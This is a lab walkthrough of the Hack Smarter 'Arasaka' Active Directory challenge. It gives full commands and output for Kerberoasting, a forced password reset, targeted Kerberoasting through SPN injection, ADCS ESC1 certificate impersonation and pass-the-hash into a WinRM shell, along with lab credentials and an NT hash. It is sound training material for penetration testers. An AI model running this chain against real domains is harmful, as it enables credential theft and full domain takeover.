
![Arasaka-0](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-0.png)

> [!INFO] 🎯 Target Profile
>
> | Field | Value |
> | --- | --- |
> | **Platform** | Hack Smarter — Challenge Lab (Easy), by Henry Lever |
> | **OS** | Windows Server 2022 — Build 20348 |
> | **Hostname** | `DC01` |
> | **Domain** | `hacksmarter.local` (fully integrated AD, `DC01` is the DC, CA is `hacksmarter-DC01-CA`) |
> | **Target IP** | `10.0.29.129` |
> | **Difficulty** | Easy |
> | **Starting Creds** | `faraday:hacksmarter123` (assumed-breach, standard domain user) |
> | **Outcome** | `faraday` → Kerberoast `alt.svc` → `GenericAll` on `yorinobu` → `GenericWrite` on `soulkiller.svc` → ADCS **ESC1** → Domain Admin (`the_emperor`) |

## 📑 Contents

- [[#Objective]]
- [[#1. Initial Reconnaissance]]
- [[#2. Hosts File & Protocol Sweep]]
- [[#3. SMB Share Enumeration]]
- [[#4. User Enumeration]]
- [[#5. AS-REP Roasting]]
- [[#6. BloodHound Collection]]
- [[#7. Kerberoasting — alt.svc]]
- [[#8. GenericAll Abuse — alt.svc → yorinobu]]
- [[#9. GenericWrite Abuse — Targeted Kerberoasting on soulkiller.svc]]
- [[#10. ADCS Discovery — Certificate Service Membership]]
- [[#11. ESC1 — First Attempt (Administrator, Dead End)]]
- [[#12. ESC1 — Pivoting to the_emperor]]
- [[#13. Domain Admin Shell]]
- [[#Attack Chain Summary]]
- [[#Lessons Learned]]
- [[#References]]

---

## Objective

> [!INFO] 🧭 The Box
> You are a member of the Hack Smarter Red Team. This penetration test operates under an **assumed breach scenario**, starting with valid credentials for a standard domain user, `faraday`. The goal is to simulate a realistic attack — identify and chain misconfigurations to escalate from a standard user to **Domain Administrator**.

---

## 1. Initial Reconnaissance

```bash
rustscan -a 10.0.29.129 --ulimit 5000 -- -sC -sV -oN nmap-tcp.txt
```

```text
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.

Open 10.0.29.129:53     Open 10.0.29.129:88     Open 10.0.29.129:135
Open 10.0.29.129:139    Open 10.0.29.129:389    Open 10.0.29.129:445
Open 10.0.29.129:464    Open 10.0.29.129:593    Open 10.0.29.129:636
Open 10.0.29.129:3268   Open 10.0.29.129:3269   Open 10.0.29.129:3389
Open 10.0.29.129:5985   Open 10.0.29.129:9389

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap          Active Directory LDAP (Domain: hacksmarter.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http
636/tcp   open  ssl/ldap
3268/tcp  open  ldap          Global Catalog
3269/tcp  open  ssl/ldap
3389/tcp  open  ms-wbt-server
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
9389/tcp  open  mc-nmf        .NET Message Framing

| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
rdp-ntlm-info:
|   Target_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
```

53/88/389/636/3268 together make this an unambiguous **Domain Controller** — full AD, not a standalone box like [[New-Hire 🏆]]. The certificate issuer `hacksmarter-DC01-CA` is the first hint an **ADCS** instance exists, which becomes the final privesc path ([[#10. ADCS Discovery — Certificate Service Membership|Section 10]]). No point probing RDP manually — WinRM (5985) is the realistic remote-access route once credentials escalate.

---

## 2. Hosts File & Protocol Sweep

With the DC identified, generate the hosts file and confirm the starting creds work over SMB in one shot:

```bash
nxc smb 10.0.29.129 -u 'faraday' -p 'hacksmarter123' --generate-hosts-file host
cat host | sudo tee -a /etc/hosts
```

![Arasaka-1](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-1.png)

```text
[*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
[+] hacksmarter.local\faraday:hacksmarter123
```

`faraday:hacksmarter123` authenticates cleanly, and **Null Auth is also allowed** — worth a report line on its own, but `faraday` is the faster path in. **Signing:True** means no SMB relay here.

Next, sweep every protocol at once with a multi-protocol auth tool ([`nxs`](https://github.com/nicetrykiddo/nxs) — see [[nxs 🎖️]]) rather than testing SMB, LDAP, RDP and WinRM one at a time:

```bash
nxs 10.0.29.129 -u 'faraday' -p 'hacksmarter123'
```

![Arasaka-2](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-2.png)

| Protocol | Result | Notes |
|---|---|---|
| WMI | auth ok, no output | no usable identity command |
| **LDAP** | **READ** | enumerated all **15 domain users** in one pass |
| SMB | READ | `NETLOGON` / `SYSVOL` readable |
| RDP | auth ok | not pursued — no GUI access needed |
| WinRM | ❌ rejected | `faraday` isn't in Remote Management Users |

LDAP alone just handed over the full user list — no RID brute-force needed here, unlike [[New-Hire 🏆]].

---

## 3. SMB Share Enumeration

```bash
nxc smb 10.0.29.129 -u 'faraday' -p 'hacksmarter123' -M spider_plus
```

![Arasaka-3](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-3.png)

| Share | Permissions | Remark |
|---|---|---|
| ADMIN$ | — | Remote Admin |
| C$ | — | Default share |
| IPC$ | READ | Remote IPC |
| NETLOGON | READ | Logon server share |
| SYSVOL | READ | Logon server share |

No custom shares — only the AD defaults. Pulled the full SYSVOL/NETLOGON tree anyway to be thorough:

![Arasaka-4](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-4.png)

Just the default `GPT.INI` / `GptTmpl.inf` / `Registry.pol` for the two built-in GPOs — no scripts, no stashed credentials. Confirmed dead end, move to user enumeration.

---

## 4. User Enumeration

```bash
nxc smb 10.0.29.129 -u 'faraday' -p 'hacksmarter123' --users
```

![Arasaka-5](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-5.png)

```text
Administrator   Built-in account for administering the computer/domain
Guest           Built-in account for guest access to the computer/domain
krbtgt          Key Distribution Center Service Account
Goro            Loyal to a fault
alt.svc         Trapped for eternity
Yorinobu        (no description)
Hanako          Waiting at embers
Faraday         (no description)
Smasher         (no description)
Soulkiller.svc  Certificate managment for soulkiller AI
Hellman         (no description)
kei.svc         Trapped for eternity
Silverhand.svc  Trapped for eternity
Oda             (no description)
the_emperor     (no description)
```

`Soulkiller.svc`'s description — _"Certificate managment for soulkiller AI"_ — is the giveaway that gets confirmed later: this account sits in an ADCS-adjacent group ([[#10. ADCS Discovery — Certificate Service Membership|Section 10]]). Everything else is lab flavor text, but the account list itself is what matters — it's the full attack surface for the next steps.

---

## 5. AS-REP Roasting

Before touching Kerberoasting, check the faster, pre-auth-only win ([[ASREPRoasting 🎫]]):

```bash
nxc ldap 10.0.29.129 -u 'faraday' -p 'hacksmarter123' --asreproast asrep_hashes.txt
```

![Arasaka-6](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-6.png)

```text
No entries found!
```

Every account has Kerberos pre-authentication enabled — no free ASREP hashes. Confirms the next move has to be **Kerberoasting** (which needs valid creds, which we already have) rather than this (which needs none).

---

## 6. BloodHound Collection

```bash
rusthound-ce -d hacksmarter.local -u 'faraday' -p 'hacksmarter123' -n 10.0.29.129 -o ./rusthound_output
```

Ingest the resulting JSON into BloodHound CE ([[BloodHound 🩸]]) and run the saved **"All Kerberoastable Users"** Cypher query rather than manually hunting SPNs:

![Arasaka-7](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-7.png)

```cypher
MATCH (u:User)
WHERE u.hasspn=true AND u.enabled = true AND NOT u.objectid ENDS WITH '-502'
AND NOT COALESCE(u.gmsa, false) = true AND NOT COALESCE(u.msa, false) = true
RETURN u LIMIT 100
```

One hit: **`alt.svc`**. BloodHound did in one query what would otherwise take a manual LDAP SPN sweep.

---

## 7. Kerberoasting — alt.svc

```bash
impacket-GetUserSPNs hacksmarter.local/faraday:hacksmarter123 -dc-ip 10.0.29.129 -request -outputfile tgs_hashes.txt
```

![Arasaka-8](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-8.png)

```text
ServicePrincipalName           Name     MemberOf   PasswordLastSet
AI/blackwall.hacksmarter.local alt.svc             2025-09-21 11:07:42
```

TGS-REP (`$krb5tgs$23$...`) recovered for `alt.svc`. Crack offline:

```bash
hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt
```

```text
alt.svc:babygirl1
```

Confirm the credential works before relying on it:

```bash
nxc ldap 10.0.29.129 -u 'alt.svc' -p 'babygirl1'
```

> [!SUCCESS] 🔑 Round 1 Credentials
> `alt.svc : babygirl1` — recovered via Kerberoasting, valid over LDAP.

---

## 8. GenericAll Abuse — alt.svc → yorinobu

Back in BloodHound, mark `alt.svc` as owned and check its **Outbound Object Control**:

![Arasaka-9](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-9.png)

`alt.svc` holds **`GenericAll`** on `yorinobu` — full control, including a forced password reset ([[ACLs 🛂#7. ForceChangePassword|ACL Abuse §7]]). Abuse it with `bloodyAD`:

```bash
bloodyad -H DC01.hacksmarter.local -d hacksmarter.local -u 'alt.svc' -p 'babygirl1' set password 'yorinobu' 'Password1234!'
```

```text
[+] Password changed successfully!
```

Verify:

```bash
nxc smb 10.0.29.129 -u 'Yorinobu' -p 'Password1234!'
```

> [!SUCCESS] 🔑 Round 2 Credentials
> `yorinobu : Password1234!` — set via `GenericAll` forced password change.

---

## 9. GenericWrite Abuse — Targeted Kerberoasting on soulkiller.svc

Enumerate `yorinobu` in BloodHound next:

![Arasaka-10](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-10.png)

`yorinobu` holds **`GenericWrite`** on `Soulkiller.svc`. `GenericWrite` on a user with no existing SPN enables a **Targeted Kerberoast** ([[ACLs 🛂#4. GenericWrite → Targeted Kerberoasting|ACL Abuse §4]]): plant a fake SPN, request a TGS for it, crack offline, then — in a real engagement — clean the SPN back up.

**Add the SPN with bloodyAD:**

```bash
bloodyad -H DC01.hacksmarter.local -d hacksmarter.local -u 'yorinobu' -p 'Password1234!' set object 'soulkiller.svc' servicePrincipalName -v 'nonexistent/BLAHBLAH'
```

```text
[+] soulkiller.svc's servicePrincipalName has been updated
```

**Request the TGS with Impacket:**

```bash
impacket-GetUserSPNs 'hacksmarter.local/yorinobu:Password1234!' -dc-ip 10.0.29.129 -request-user 'Soulkiller.svc' -outputfile 'soulkiller.svc.hash'
```

![Arasaka-11](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-11.png)

**Crack with hashcat:**

```bash
hashcat -m 13100 soulkiller.svc.hash /usr/share/wordlists/rockyou.txt
```

```text
Soulkiller.svc:MYpassword123#
```

> [!SUCCESS] 🔑 Round 3 Credentials
> `Soulkiller.svc : MYpassword123#` — recovered via `GenericWrite` → SPN injection → offline crack (Targeted Kerberoasting).

---

## 10. ADCS Discovery — Certificate Service Membership

BloodHound shows `Soulkiller.svc` sitting in a **Certificate Service** group — a strong signal to check ADCS, and it lines up with the account's own description from [[#4. User Enumeration|Section 4]] ("Certificate managment for soulkiller AI"):

![Arasaka-12](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-12.png)

```bash
certipy-ad find -u 'soulkiller.svc@hacksmarter.local' -p 'MYpassword123#' -dc-ip 10.0.29.129 -vulnerable -stdout
```

```text
[!] Vulnerabilities    ESC1
```

**ESC1 — Misconfigured Template (Attacker-Supplied SAN).** Conditions: low-priv enrollment rights + `ENROLLEE_SUPPLIES_SUBJECT` + Client Authentication EKU + no manager approval — exactly what the `AI_Takeover` template grants. See [[AD-CS-ESC1-4-8-Certifried 📜]].

---

## 11. ESC1 — First Attempt (Administrator, Dead End)

Request a certificate impersonating the obvious target first:

```bash
certipy-ad req -u 'soulkiller.svc@hacksmarter.local' -p 'MYpassword123#' -dc-ip 10.0.29.129 \
  -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn 'administrator@hacksmarter.local'
```

```text
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hacksmarter.local'
[*] Wrote certificate and private key to 'administrator.pfx'
```

Authenticate with it to pull a TGT + NT hash:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.29.129
```

![Arasaka-13](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-13.png)

```text
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_KEY_EXPIRED
    (Password has expired; change password to reset)
```

The cert is valid, but `Administrator`'s password has expired, which blocks PKINIT from issuing a TGT. Rather than fight the expiry (e.g. an LDAP-shell password reset), check whether there's a second Domain Admin to target instead.

---

## 12. ESC1 — Pivoting to the_emperor

Back in BloodHound, Domain Admins has two members:

![Arasaka-14](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-14.png)

`Administrator` and **`the_emperor`** — so repeat the ESC1 request against the account that isn't expired:

```bash
certipy-ad req -u 'soulkiller.svc@hacksmarter.local' -p 'MYpassword123#' -dc-ip 10.0.29.129 \
  -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn 'the_emperor@hacksmarter.local'
```

![Arasaka-15](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-15.png)

```text
[*] Got certificate with UPN 'the_emperor@hacksmarter.local'
[*] Wrote certificate and private key to 'the_emperor.pfx'
```

```bash
certipy-ad auth -pfx the_emperor.pfx -dc-ip 10.0.29.129 -username THE_EMPEROR
```

![Arasaka-16](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-16.png)

```text
[*] Got TGT
[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```

TGT and NT hash recovered — ESC1 lands cleanly on the second Domain Admin.

> [!SUCCESS] 🔑 Final Credential
> `the_emperor` NT hash — recovered via ESC1 PKINIT authentication (Administrator was a dead end only because of password expiry, not a flaw in the path).

---

## 13. Domain Admin Shell

Validate the hash before committing to a shell:

```bash
nxs 10.0.29.129 -u 'the_emperor' --hash aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```

![Arasaka-17](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-17.png)

```text
[!] SMB    ADMIN   ADMIN$[READ+WRITE], C$[READ+WRITE], NETLOGON[READ+WRITE], SYSVOL[READ+WRITE]
[+] WINRM  EXEC    whoami: hacksmarter\the_emperor
```

Full admin over SMB and WinRM execution rights — pass-the-hash into a shell:

```bash
evil-winrm -i 10.0.29.129 -u 'the_emperor' --hash d87640b0d83dc7f90f5f30bd6789b133
```

![Arasaka-18](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/Arasaka-18.png)

```powershell
*Evil-WinRM* PS C:\Users\the_emperor\Documents> type "C:\Users\administrator\Desktop\root.txt"
```

Domain Administrator — flag retrieved from `Administrator`'s desktop, confirming full domain compromise despite never needing the `Administrator` account's own (expired) password.

---

## Attack Chain Summary

```text
faraday:hacksmarter123 (assumed breach)
├─ LDAP/SMB sweep → full user list, no custom shares, no AS-REP roastable users
└─ BloodHound → alt.svc is Kerberoastable
   └─ cracked (rockyou) → alt.svc:babygirl1
      └─ GenericAll → force-reset yorinobu's password
         └─ yorinobu:Password1234!
            └─ GenericWrite → plant SPN on Soulkiller.svc → Targeted Kerberoast
               └─ cracked → Soulkiller.svc:MYpassword123#
                  └─ Soulkiller.svc is a Certificate Service group member
                     └─ Certipy → AI_Takeover template vulnerable to ESC1
                        ├─ ESC1 as Administrator → KDC_ERR_KEY_EXPIRED (dead end)
                        └─ ESC1 as the_emperor → TGT + NT hash
                           └─ pass-the-hash (evil-winrm) → Domain Admin shell → root.txt
```

---

## Lessons Learned

- **A multi-protocol auth sweep (`nxs`) beats testing SMB/LDAP/RDP/WinRM one at a time** — one pass showed exactly where `faraday` could and couldn't go.
- **LDAP read access can hand over the full user list for free** — no RID brute-force needed if LDAP is already open.
- **Account descriptions are free intel** — `Soulkiller.svc`'s description named the exact subsystem (certificates) that turned out to be the privesc path.
- **Always run AS-REP roasting before Kerberoasting** — it's free and needs no valid creds; ruling it out early avoids wasted time.
- **BloodHound's saved Cypher queries save real time** — "All Kerberoastable Users" found `alt.svc` without manually diffing SPNs.
- **`GenericAll`/`GenericWrite` on a user is a password-reset or SPN-injection primitive** — chase every edge in Outbound Object Control, not just group memberships.
- **`GenericWrite` without a pre-existing SPN = Targeted Kerberoasting** — plant an SPN, roast, crack, done.
- **A failed privesc attempt isn't necessarily a wrong path** — `KDC_ERR_KEY_EXPIRED` on `Administrator` meant the account's password had expired, not that ESC1 was invalid. Checking for a second Domain Admin (`the_emperor`) recovered the chain immediately.
- **Validate a hash with an auth-check tool before committing to a shell** — confirms both the credential and which protocols it actually unlocks.

---

## References

- [RustScan (GitHub)](https://github.com/bee-san/RustScan)
- [NetExec (GitHub)](https://github.com/Pennyw0rth/NetExec)
- [nxs (GitHub)](https://github.com/nicetrykiddo/nxs)
- [RustHound-CE (GitHub)](https://github.com/OPENCYBER-FR/RustHound-CE)
- [BloodHound CE](https://bloodhound.specterops.io/)
- [bloodyAD (GitHub)](https://github.com/CravateRouge/bloodyAD)
- [targetedKerberoast (GitHub)](https://github.com/ShutdownRepo/targetedKerberoast)
- [Impacket (GitHub)](https://github.com/fortra/impacket)
- [Certipy Wiki — Privilege Escalation](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Hashcat](https://hashcat.net/hashcat/)

---

**🏷️ Tags:** `lab` `ctf` `windows` `active-directory`

---

